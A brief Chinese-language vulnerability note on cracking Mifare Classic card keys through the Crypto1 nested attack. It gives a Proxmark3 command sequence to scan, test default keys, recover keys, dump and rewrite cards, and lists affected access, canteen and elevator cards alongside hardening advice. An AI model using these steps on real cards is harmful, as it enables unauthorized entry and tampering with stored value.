---
title: [近源] Mifare Classic 密钥破解
cve: -
severity: medium
cvss: 6.5
product: Mifare Classic 1K / 4K（M1 卡）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
Crypto1 流密码有已知弱点，nested attack 可用一个已知密钥推出同一扇区的其他密钥。

## 工具
```
Proxmark3（最完整）
ACR122U + mfcuk / mfoc
ChameleonMini
```

## 流程（Proxmark3）
```bash
# 1 找卡
hf 14a scan

# 2 用默认密钥试（很多卡没改）
hf mf chk --1k

# 3 拿到一个密钥后跑 nested
hf mf nested --1k --blk 0 -a -k FFFFFFFFFFFF

# 4 解出全部密钥后 dump
hf mf dump

# 5 改数据后写回（模拟卡）
hf mf restore
```

## 影响
门禁、饭卡、电梯卡、部分停车卡。

## 加固
```
换 CPU 卡（DESFire EV2 / Plus）
卡上数据加应用层认证
```
